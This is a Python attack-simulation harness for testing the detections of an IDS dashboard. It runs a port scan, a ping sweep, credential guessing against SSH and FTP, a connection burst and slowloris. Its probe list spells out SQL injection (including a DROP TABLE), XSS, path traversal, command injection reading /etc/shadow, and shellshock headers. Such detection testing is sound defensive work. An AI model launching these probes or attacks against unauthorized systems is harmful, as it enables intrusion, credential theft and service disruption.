#!/usr/bin/env python3
"""SentinelNet attack-simulation harness - AUTHORIZED TESTING ONLY.

Run this on a SECOND machine on the same network as the Windows host running
SentinelNet. It generates the classes of network traffic the dashboard's ML
model (CICIDS2017-style) and Suricata ET Open rules are meant to detect:

    port_scan        TCP connect scan across a port range      -> PortScan
    ping_sweep       ICMP sweep of the monitored subnet        -> recon /scan
    http_attack      SQLi / XSS / traversal / shellshock probes-> Web Attack
    ssh_bruteforce   repeated failed SSH logins                 -> SSH-Patator
    ftp_bruteforce   repeated failed FTP logins                 -> FTP-Patator
    dos_burst        rapid connect/close burst to one port      -> DoS
    slowloris        slow partial-HTTP connection hold (small)  -> DoS

These are PROBES, not exploits: no payloads execute code, nothing is
destroyed, every rate is deliberately mild. Use ONLY against hosts you own
or have explicit written permission to test.

Usage:
    python testing.py --target 10.0.0.5 --tests all
    python testing.py --target 10.0.0.5 --tests port_scan,http_attack
    python testing.py --list
    python testing.py --target 10.0.0.5 --tests dos_burst --intensity 3

After running, watch the SentinelNet dashboard (or /api/health and the
Incidents page) for matching flows, ML scores and Suricata alerts.
If response.dry_run is false and isolation triggers, your attacker IP may be
firewalled off by the Windows host - that is detection + response working.
"""
from __future__ import annotations

import argparse
import random
import socket
import string
import subprocess
import sys
import time
from dataclasses import dataclass, field

# ------------------------------------------------------------------ payloads
# Classic IDS test strings (OWASP/SET-style probes). They look like attacks
# to signatures and to the ML flow features, but do not exploit anything by
# themselves against a patched server.
HTTP_PROBES: list[tuple[str, str, str]] = [
    # (label, method-path, extra headers/body)
    ("sqli-or-1", "GET",
     "/index.php?id=1'%20OR%20'1'='1'%20--%20- HTTP/1.1"),
    ("sqli-union", "GET",
     "/product.php?id=1'%20UNION%20SELECT%20null,null,null--%20- HTTP/1.1"),
    ("sqli-drop-table", "GET",
     "/login.php?user=admin';%20DROP%20TABLE%20users;-- HTTP/1.1"),
    ("xss-script", "GET",
     "/search.php?q=<script>alert('xss')</script> HTTP/1.1"),
    ("path-traversal-unix", "GET",
     "/../../../../etc/passwd HTTP/1.1"),
    ("path-traversal-win", "GET",
     "/..%5c..%5c..%5cwindows%5cwin.ini HTTP/1.1"),
    ("cmd-injection-semicolon", "GET",
     "/ping.php?host=127.0.0.1;%20cat%20/etc/passwd HTTP/1.1"),
    ("cmd-injection-pipe", "GET",
     "/download.php?file=|cat%20/etc/shadow HTTP/1.1"),
    ("shellshock-ua", "GET",
     "/cgi-bin/test.cgi HTTP/1.1",
     "User-Agent: () { :; }; echo; /bin/cat /etc/passwd\r\n"),
    ("shellshock-header", "GET",
     "/cgi-bin/status HTTP/1.1",
     "Custom-Header: () { _; } >_ [() { :; }; echo; /bin/uname -a]\r\n"),
    ("sqlmap-ua", "GET",
     "/vuln.php?id=1 HTTP/1.1",
     "User-Agent: sqlmap/1.7.2#stable (https://sqlmap.org)\r\n"),
    ("nikto-ua", "GET",
     "/ HTTP/1.1",
     "User-Agent: Nikto/2.5.0 (https://cirt.net/Nikto_Web_Server_Scanner)\r\n"),
    ("nmap-scripts-ua", "GET",
     "/ HTTP/1.1",
     "User-Agent: Mozilla/5.0 (compatible; Nmap Scripting Engine; "
     "https://nmap.org/book/nse.html)\r\n"),
]

SSH_GUESSES = [
    ("root", "root"), ("root", "toor"), ("root", "password"),
    ("admin", "admin"), ("admin", "password"), ("admin", "123456"),
    ("administrator", "administrator"), ("test", "test"),
    ("guest", "guest"), ("user", "user"),
]

FTP_GUESSES = [
    ("anonymous", "test@example.com"), ("ftp", "ftp"), ("admin", "admin"),
    ("root", "root"), ("test", "test"), ("user", "password"),
]

COMMON_PORTS = [
    21, 22, 23, 25, 53, 80, 110, 111, 135, 139, 143, 443, 445, 993, 995,
    1433, 1521, 3306, 3389, 5432, 5900, 8080, 8443, 9090,
]


# ------------------------------------------------------------------ helpers
@dataclass
class Result:
    name: str
    actions: int = 0
    ok: int = 0
    fail: int = 0
    elapsed: float = 0.0
    notes: list[str] = field(default_factory=list)


def banner(title: str) -> None:
    print(f"\n{'=' * 66}\n  [{title}]\n{'=' * 66}")


def tcp_connect(host: str, port: int, timeout: float) -> socket.socket | None:
    try:
        s = socket.create_connection((host, port), timeout=timeout)
        return s
    except OSError:
        return None


def send_recv(sock: socket.socket, payload: bytes, timeout: float = 2.0) -> bytes:
    sock.settimeout(timeout)
    try:
        sock.sendall(payload)
        return sock.recv(512)
    except OSError:
        return b""


# -------------------------------------------------------------------- tests
def test_port_scan(host: str, args: argparse.Namespace) -> Result:
    """TCP connect scan - the flow table fills with short SYNs to many ports."""
    r = Result("port_scan")
    lo, hi = args.port_range
    ports = list(range(lo, hi + 1))
    banner(f"PORT SCAN  {host}  ports {lo}-{hi}  ({len(ports)} ports)")
    t0 = time.time()
    for i, port in enumerate(ports, 1):
        if args.stop_event is not None and args.stop_event.is_set():
            r.notes.append("aborted by user")
            break
        r.actions += 1
        sock = tcp_connect(host, port, args.timeout)
        if sock is not None:
            r.ok += 1
            try:
                sock.sendall(b"HEAD / HTTP/1.0\r\n\r\n")   # grab banner
                sock.recv(256)
            except OSError:
                pass
            sock.close()
        else:
            r.fail += 1
        if i % 25 == 0 or i == len(ports):
            print(f"  scanned {i}/{len(ports)} ports "
                  f"({r.ok} open/answered)", flush=True)
        time.sleep(args.delay)
    r.elapsed = time.time() - t0
    r.notes.append("expect: PortScan-class flows + Suricata ET SCAN alerts")
    return r


def test_ping_sweep(host: str, args: argparse.Namespace) -> Result:
    """ICMP sweep of the monitored subnet via the system ping binary."""
    r = Result("ping_sweep")
    base = host.rsplit(".", 1)[0]
    banner(f"PING SWEEP  {base}.1-254")
    t0 = time.time()
    for i in range(1, 255):
        ip = f"{base}.{i}"
        r.actions += 1
        cmd = ["ping", "-n", "1", "-w", "500", ip] if sys.platform == "win32" \
            else ["ping", "-c", "1", "-W", "1", ip]
        try:
            rc = subprocess.run(cmd, capture_output=True, timeout=3).returncode
        except (OSError, subprocess.TimeoutExpired):
            rc = 1
        if rc == 0:
            r.ok += 1
            print(f"  {ip} up", flush=True)
        else:
            r.fail += 1
        if i % 50 == 0:
            print(f"  swept {i}/254", flush=True)
    r.elapsed = time.time() - t0
    r.notes.append("expect: many short ICMP flows in the dashboard")
    return r


def test_http_attack(host: str, args: argparse.Namespace) -> Result:
    """Fire the web-attack probe set at the target HTTP port."""
    r = Result("http_attack")
    port = args.http_port
    banner(f"WEB ATTACK PROBES  {host}:{port}  ({len(HTTP_PROBES)} probes x "
           f"{args.repeat} reps)")
    t0 = time.time()
    for rep in range(args.repeat):
        for label, method, request_line, *extra in HTTP_PROBES:
            if args.stop_event is not None and args.stop_event.is_set():
                r.notes.append("aborted by user")
                break
            r.actions += 1
            sock = tcp_connect(host, port, args.timeout)
            if sock is None:
                r.fail += 1
                continue
            headers = (
                f"{request_line}\r\n"
                f"Host: {host}\r\n"
                f"Accept: */*\r\n"
            )
            for h in extra:
                headers += h if h.endswith("\r\n") else h + "\r\n"
            headers += "\r\n"
            send_recv(sock, headers.encode("utf-8", "replace"))
            sock.close()
            r.ok += 1
            print(f"  rep {rep + 1}/{args.repeat}  {label}", flush=True)
            time.sleep(args.delay)
    r.elapsed = time.time() - t0
    r.notes.append("expect: Web Attack-class flows + Suricata ET WEB_SERVER / "
                   "ET EXPLOIT alerts (SQLi, traversal, shellshock, scanner UAs)")
    return r


def _bruteforce(host: str, port: int, guesses: list[tuple[str, str]],
                proto: str, args: argparse.Namespace) -> Result:
    r = Result(f"{proto}_bruteforce")
    banner(f"{proto.upper()} BRUTE FORCE  {host}:{port}  "
           f"({len(guesses)} creds x {args.repeat} reps)")
    t0 = time.time()
    for rep in range(args.repeat):
        for user, pw in guesses:
            if args.stop_event is not None and args.stop_event.is_set():
                r.notes.append("aborted by user")
                break
            r.actions += 1
            sock = tcp_connect(host, port, args.timeout)
            if sock is None:
                r.fail += 1
                continue
            if proto == "ssh":
                send_recv(sock, b"SSH-2.0-OpenSSH_8.9p1 SentinelNetTest\r\n",
                          timeout=3.0)
                # servers vary; just push a bogus auth attempt bytes and move on
                send_recv(sock, b"\x00\x00\x00\x1c\x06\x14test-auth-probe",
                          timeout=2.0)
            else:   # ftp
                send_recv(sock, b"", timeout=1.5)          # server greeting
                send_recv(sock, f"USER {user}\r\n".encode(), timeout=2.0)
                send_recv(sock, f"PASS {pw}\r\n".encode(), timeout=2.0)
            sock.close()
            r.ok += 1
            print(f"  rep {rep + 1}/{args.repeat}  {user}:{pw}", flush=True)
            time.sleep(args.delay)
    r.elapsed = time.time() - t0
    r.notes.append(f"expect: {proto.upper()}-Patator-class flows "
                   "(many failed auths from one source)")
    return r


def test_ssh_bruteforce(host: str, args: argparse.Namespace) -> Result:
    """Repeated failed SSH logins - Patator-style credential guessing."""
    return _bruteforce(host, args.ssh_port, SSH_GUESSES, "ssh", args)


def test_ftp_bruteforce(host: str, args: argparse.Namespace) -> Result:
    """Repeated failed FTP logins - Patator-style credential guessing."""
    return _bruteforce(host, args.ftp_port, FTP_GUESSES, "ftp", args)


def test_dos_burst(host: str, args: argparse.Namespace) -> Result:
    """Rapid connect/close burst - short-lived flood of flows to one port.

    Mild by design: `count` connections spread over a few seconds. Raise with
    --intensity (1=gentle, 2=moderate, 3=noticeable). Not a real flood.
    """
    r = Result("dos_burst")
    count = {1: 150, 2: 400, 3: 800}[args.intensity]
    port = args.http_port
    banner(f"DoS BURST  {host}:{port}  {count} rapid connections "
           f"(intensity {args.intensity})")
    t0 = time.time()
    for i in range(count):
        if args.stop_event is not None and args.stop_event.is_set():
            r.notes.append("aborted by user")
            break
        r.actions += 1
        sock = tcp_connect(host, port, args.timeout)
        if sock is not None:
            r.ok += 1
            sock.close()
        else:
            r.fail += 1
        if (i + 1) % 100 == 0:
            print(f"  {i + 1}/{count} connections "
                  f"({time.time() - t0:.1f}s)", flush=True)
    r.elapsed = time.time() - t0
    r.notes.append("expect: high flow rate to one dport -> DoS-class scores; "
                   "keep intensity low on shared networks")
    return r


def test_slowloris(host: str, args: argparse.Namespace) -> Result:
    """Hold a small number of partial HTTP connections open (classic test).

    Gentle: default 20 parallel sockets held for 15 seconds. This is a known
    DoS *technique* used here only to generate detectable traffic patterns.
    """
    r = Result("slowloris")
    n = 20
    hold_s = 15.0
    port = args.http_port
    banner(f"SLOWLORIS  {host}:{port}  {n} partial connections, "
           f"held {hold_s:.0f}s")
    t0 = time.time()
    socks: list[socket.socket] = []
    for i in range(n):
        r.actions += 1
        sock = tcp_connect(host, port, args.timeout)
        if sock is None:
            r.fail += 1
            continue
        try:
            sock.sendall(b"GET / HTTP/1.1\r\nHost: test\r\n"
                         b"X-a: " + b"a" * 50)
        except OSError:
            pass
        socks.append(sock)
        r.ok += 1
        time.sleep(0.2)
    print(f"  holding {len(socks)} sockets for {hold_s:.0f}s...", flush=True)
    deadline = time.time() + hold_s
    while time.time() < deadline:
        for sock in socks:
            try:
                sock.sendall(b"X-b: b\r\n")            # keep alive, drip-feed
            except OSError:
                pass
        time.sleep(3.0)
    for sock in socks:
        try:
            sock.close()
        except OSError:
            pass
    r.elapsed = time.time() - t0
    r.notes.append("expect: many long-lived incomplete HTTP flows -> "
                   "DoS / web-attack features")
    return r


TESTS = {
    "port_scan": test_port_scan,
    "ping_sweep": test_ping_sweep,
    "http_attack": test_http_attack,
    "ssh_bruteforce": test_ssh_bruteforce,
    "ftp_bruteforce": test_ftp_bruteforce,
    "dos_burst": test_dos_burst,
    "slowloris": test_slowloris,
}


# --------------------------------------------------------------------- main
def parse_args(argv: list[str] | None = None) -> argparse.Namespace:
    p = argparse.ArgumentParser(
        description="SentinelNet attack-simulation harness "
                    "(authorized testing only)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__)
    p.add_argument("--target", metavar="IP",
                   help="IP of the Windows host running SentinelNet "
                        "(required unless --list)")
    p.add_argument("--tests", default="all",
                   help="comma-separated test names, or 'all' (default)")
    p.add_argument("--list", action="store_true", help="list tests and exit")
    p.add_argument("--port-range", default="1-1024", metavar="LO-HI",
                   help="port range for port_scan (default 1-1024)")
    p.add_argument("--http-port", type=int, default=80,
                   help="HTTP port for web/DoS tests (default 80)")
    p.add_argument("--ssh-port", type=int, default=22,
                   help="SSH port for bruteforce (default 22)")
    p.add_argument("--ftp-port", type=int, default=21,
                   help="FTP port for bruteforce (default 21)")
    p.add_argument("--delay", type=float, default=0.05,
                   help="seconds between actions (default 0.05)")
    p.add_argument("--timeout", type=float, default=1.0,
                   help="per-connection timeout seconds (default 1.0)")
    p.add_argument("--repeat", type=int, default=2,
                   help="repetition count for probe sets (default 2)")
    p.add_argument("--intensity", type=int, choices=(1, 2, 3), default=1,
                   help="dos_burst strength: 1 gentle, 3 noticeable "
                        "(default 1)")
    args = p.parse_args(argv)

    if args.list:
        print("Available tests:")
        for name, fn in TESTS.items():
            doc = (fn.__doc__ or "").strip().splitlines()[0]
            print(f"  {name:16} {doc}")
        sys.exit(0)

    if not args.target:
        p.error("--target is required (the SentinelNet host's IP)")
    try:
        socket.inet_aton(args.target)
    except OSError:
        p.error(f"--target is not a valid IPv4 address: {args.target}")
    if args.target.startswith(("224.", "239.", "255.")) or args.target.endswith(
            (".0", ".255")):
        p.error("--target looks like a network/broadcast address")

    if args.tests == "all":
        args.selected = list(TESTS)
    else:
        args.selected = [t.strip() for t in args.tests.split(",") if t.strip()]
        unknown = [t for t in args.selected if t not in TESTS]
        if unknown:
            p.error(f"unknown test(s): {', '.join(unknown)} "
                    f"(choose from {', '.join(TESTS)})")
    lo, _, hi = args.port_range.partition("-")
    args.port_range = (int(lo), int(hi or lo))
    if not (1 <= args.port_range[0] <= args.port_range[1] <= 65535):
        p.error("--port-range must be 1-65535 and LO <= HI")
    return args


def main(argv: list[str] | None = None) -> int:
    args = parse_args(argv)
    import threading
    args.stop_event = threading.Event()

    def _sigint(_sig, _frm):  # pragma: no cover - interactive
        print("\n! abort requested - finishing current action...")
        args.stop_event.set()

    import signal
    try:
        signal.signal(signal.SIGINT, _sigint)
    except (ValueError, OSError):   # non-main thread / unsupported platform
        pass

    print("=" * 66)
    print("  SENTINELNET ATTACK SIMULATION - AUTHORIZED TESTING ONLY")
    print("=" * 66)
    print(f"  target : {args.target}")
    print(f"  tests  : {', '.join(args.selected)}")
    print("  Only run this against hosts you own or are permitted to test.")
    print("  Watch the SentinelNet dashboard for matching detections.")
    if args.delay < 0.01:
        print("  NOTE: --delay < 0.01 makes traffic unnaturally fast; the "
              "ML model may score it oddly. Prefer the default.")
    print("=" * 66)

    results: list[Result] = []
    for name in args.selected:
        try:
            results.append(TESTS[name](args.target, args))
        except KeyboardInterrupt:   # pragma: no cover - interactive
            args.stop_event.set()
            print("\n! interrupted - moving on")
            break
        except OSError as e:
            r = Result(name)
            r.notes.append(f"error: {e}")
            results.append(r)

    banner("SUMMARY")
    print(f"{'test':<16} {'actions':>8} {'ok':>6} {'fail':>6} {'secs':>7}")
    for r in results:
        print(f"{r.name:<16} {r.actions:>8} {r.ok:>6} {r.fail:>6} "
              f"{r.elapsed:>7.1f}")
        for note in r.notes:
            print(f"    - {note}")
    print("\nNext: open the SentinelNet dashboard on the target host and check")
    print("  - Flows / KPI cards for the attack class you just ran")
    print("  - Incidents page for correlated alerts")
    print("  - /api/health -> components.suricata for signature alerts")
    print("If response.dry_run is false, isolation may block this attacker IP")
    print("- that is detection + automated response working as designed.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
